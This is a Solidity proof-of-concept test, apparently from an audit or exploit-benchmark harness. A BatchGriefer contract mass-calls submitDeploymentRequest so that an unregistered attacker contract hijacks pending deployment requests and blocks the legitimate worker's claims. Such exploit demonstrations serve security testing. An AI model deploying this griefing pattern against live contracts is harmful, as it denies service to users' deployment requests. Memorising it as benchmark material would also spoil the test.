// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IGriefBlueprint_149_L09_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

interface IGriefStatus_149_L09_r1 {
    function requestDeploymentStatus(bytes32 requestID) external view returns (uint8, address);
}

contract BatchGriefer_149_L09_r1 {
    function grief(address bp, bytes32[] calldata pids, bytes32[] calldata rids) external {
        for (uint256 i = 0; i < pids.length; i++) {
            IGriefBlueprint_149_L09_r1(bp).submitDeploymentRequest(pids[i], rids[i]);
        }
    }
}

contract Exploit_149_L09_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid, string memory prop) private returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = address(0xBEEF);
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // First request: legitimate worker claims it before the attack.
        address user1 = address(0x1001);
        bytes32 pid1 = keccak256("pid1");
        bytes32 rid1 = _createRequest(user1, pid1, "prop1");

        vm.prank(worker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, rid1))
        );
        assertTrue(okBefore, "before probe failed");

        // Batch of fresh requests to be mass-griefed in one transaction.
        uint256 n = 5;
        bytes32[] memory pids = new bytes32[](n);
        bytes32[] memory rids = new bytes32[](n);
        for (uint256 i = 0; i < n; i++) {
            address u = address(uint160(0x2000 + i));
            pids[i] = keccak256(abi.encode("pid", i));
            rids[i] = _createRequest(u, pids[i], string(abi.encodePacked("prop", i)));
        }

        BatchGriefer_149_L09_r1 griefer = new BatchGriefer_149_L09_r1();
        griefer.grief(address(blueprint), pids, rids);

        // Every request must now be hijacked by the unregistered attacker contract.
        for (uint256 i = 0; i < n; i++) {
            (uint8 status, address deployWorker) =
                IGriefStatus_149_L09_r1(address(blueprint)).requestDeploymentStatus(rids[i]);
            assertEq(status, 2, "status not Pickup");
            assertEq(deployWorker, address(griefer), "worker not attacker");
        }

        // Fresh legitimate claim on a hijacked request must now fail.
        vm.prank(worker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pids[0], rids[0]))
        );
        assertFalse(okAfter, "after probe should fail");
    }
}
